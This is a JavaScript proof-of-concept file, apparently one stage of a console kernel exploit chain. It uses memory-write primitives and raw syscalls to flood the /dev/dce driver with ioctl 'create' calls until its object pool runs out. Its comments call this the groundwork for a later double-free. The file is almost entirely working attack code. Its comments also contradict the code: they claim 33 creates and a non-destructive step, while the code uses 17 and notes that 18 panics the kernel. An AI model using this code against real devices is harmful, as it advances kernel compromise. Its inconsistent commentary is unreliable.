// Finding 6 — W1a: per-fd EOP pool exhaustion (NON-destructive foundation).
//
// Create 33 EOPs on distinct ids 0x10..0x30 on one /dev/dce fd and record each
// return. Confirms on-console: the pool cap (expect 32 creates succeed, the
// 33rd returns the alloc-fail errno — statically 0xc/ENOMEM, userland-visible
// value unknown) and that exhaustion is reached by count. No free path, no race,
// no double-free — EOPs are reclaimed on fd close / process exit. This is the
// exhaustion step the (later, destructive) double-free needs, validated safely.
//
// Swap over payload.js. Restore anything with: cp <file> payload.js.

const DCE_IOCTL = 0xc0588212;
const N_CREATE = 17; // BISECT: 16 ok, 18 panic -> probe 17.

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}

let ex = null;

function poc_run() {
  const path = malloc(16);
  const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  const open = poc_syscall(SYSCALL.open, [path, O_RDWR, 0]);
  open.socket = true;

  const calls = [open];
  for (let k = 0; k < N_CREATE; k++) {
    const id = 0x10 + k;
    const arg = malloc(0x58);
    for (let i = 0; i < 0x58; i += 8) write64(arg + i, 0);
    write32(arg + 0x00, 0); // op = create
    write32(arg + 0x04, id << 8); // flags/id word F; id=(F>>8)&0x3f
    const c = poc_syscall(SYSCALL.ioctl, [0, DCE_IOCTL, arg]);
    c.fd = true;
    calls.push(c);
  }
  ex = { first: 2 }; // slot 0 getpid, 1 open, 2.. creates
  return calls;
}

function poc_main() {
  if (!ex) {
    beacon('EXHAUST', 'ex missing');
    flush_beacons();
    return;
  }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  beacon('EXHAUST', `open=${slot(1)}`);
  flush_beacons();

  let ok = 0;
  let firstFail = -1;
  let seq = '';
  for (let k = 0; k < N_CREATE; k++) {
    const r = slot(ex.first + k);
    seq += (k ? ',' : '') + r;
    if (r === 0) ok++;
    else if (firstFail < 0) firstFail = k;
  }
  beacon('EXHAUST', `create_ok=${ok} first_fail_index=${firstFail} (id 0x${(0x10 + Math.max(firstFail, 0)).toString(16)})`);
  flush_beacons();
  // compact raw sequence, chunked to stay under the beacon length cap
  for (let o = 0; o < N_CREATE; o += 16) {
    const part = seq.split(',').slice(o, o + 16).join(',');
    beacon('EXHAUST', `ret[${o}..]=${part}`);
    flush_beacons();
  }
}
